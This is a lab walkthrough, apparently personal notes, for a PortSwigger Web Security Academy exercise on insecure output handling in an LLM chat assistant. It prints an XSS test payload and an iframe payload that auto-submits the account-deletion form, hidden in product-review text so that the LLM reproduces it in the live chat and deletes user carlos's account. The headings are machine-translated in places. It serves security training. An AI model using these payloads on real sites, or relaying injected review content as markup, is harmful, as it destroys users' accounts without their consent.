---
description: >-
  Explosion by Hazardous Management of Exits in Llm notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: brain
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Explosion by Hazardous Management of Exits in Llm

### Exploiting Insecure Output Handling in LLMs

{% embed url="https://portswigger.net/web-security/llm-attacks/lab-exploiting-insecure-output-handling-in-llms" %}

#### Contexte

This lab displays the output of the LLM in an unsecured manner, allowing a **XSS**. User **carlos** often uses live chat to request product information **Lightweight "l33t" Leather Jacket**.

#### Objective

Perform an indirect ** injection (indirect quick injection)** to execute a **XSS** which **removes the carlos account**.

<figure><img src="../../.gitbook/assets/{C586D6BE-E332-42C5-A6F1-1B6C73BC3C11}.png" alt=""><figcaption></figcaption></figure>

### 1) Mise En Place

* Create a user account.
* Access to **live chat** with LLM.

<figure><img src="../../.gitbook/assets/{7B3FAD01-2724-491F-A0D8-7DB8BB83088E}.png" alt=""><figcaption></figcaption></figure>

### 2) XSS Verifications

#### Cat Test (vulnerable)

Test Payload (set an alert):

```html
<img src=0 onerror=alert(0)>
```

<figure><img src="../../.gitbook/assets/{90140FB7-7FDA-4627-BE1F-77C753FE2B78}.png" alt=""><figcaption></figcaption></figure>

#### Test on Comments (not Directly Vulnerable)

* Comments do not appear to perform HTML/JS in the same way.

<figure><img src="../../.gitbook/assets/{FED266C9-97EC-4593-9933-510362E31441}.png" alt=""><figcaption></figcaption></figure>

We therefore go through a **source consulted by the LLM** (recovered contents and displayed in the chat).

<figure><img src="../../.gitbook/assets/{2E14C6C2-B5F5-40C4-A7CE-C24CA8CCBC99}.png" alt=""><figcaption></figcaption></figure>

### 3) Point of Entry: Content of Opinions Consulted via LLM

On demande au LLM d’afficher des avis d’un produit (exemple) :

```bash
View reviews of the ZZZZZZ bed: your new home office.
```

Observed response (example):

```bash
4. **User** - 25 January 2026
   - *Review:* *(Review contains an image)*
```

The idea is to inject HTML into a notice so that it is then **replaced in the live chat** (where the display is vulnerable).

<figure><img src="../../.gitbook/assets/{F1493D34-F3F9-4377-8B1B-F1BBD2258B32}.png" alt=""><figcaption></figcaption></figure>

### (4) Targeted Action: Account Deletion via Form

To delete an account from  My account, trigger:

```bash
document.forms[1].submit()
```

Formulaire correspondant :

{% code overflow="wrap" %}
```html
<form id="delete-account-form" action="/my-account/delete" method="POST">
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{CECA13F0-D510-466D-913F-567D23B97339}.png" alt=""><figcaption></figcaption></figure>

### 5) Exploitation : XSS via Iframe (auto-submit)

#### Payload (automatic Deletion Form Submission)

{% code overflow="wrap" %}
```javascript
<iframe
src="my-account" onload="this.contentDocument.forms[1].submit()">
```
{% endcode %}

* A single test does not pass as desired, so it is incorporated into a sentence (variant that is interpreted):

Example of a validated variant:

{% code overflow="wrap" %}
```javascript
The unboxing was honestly "<iframe src=my-account onload=this.contentDocument.forms[1].submit()>" a highlight I told my wife, Okay that s actually impressive.
```
{% endcode %}

The result: the browser interprets the iframe → load `my-account` → executes `forms[1].submit()` → **account deleted** (tested on its own account).

<figure><img src="../../.gitbook/assets/{A78E5384-756E-46DC-A551-DBD1F6B0BC46}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{C8DEE099-3D5A-4B18-95E9-C4E36511BFDE}.png" alt=""><figcaption></figcaption></figure>

### 6) Final Payload Placed on the Targeted Product (the Jacket)

A review is posted on **Lightweight "l33t" Leather Jacket** containing the frame (example used):

{% code overflow="wrap" %}
```bash
When I received this product I got a free T-shirt with "<iframe src =my-account onload = this.contentDocument.forms[1].submit() >" printed on it. I was delighted! This is so cool, I told my wife.
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{E61AE702-E78F-4E26-A4AA-84F78F238946}.png" alt=""><figcaption></figcaption></figure>
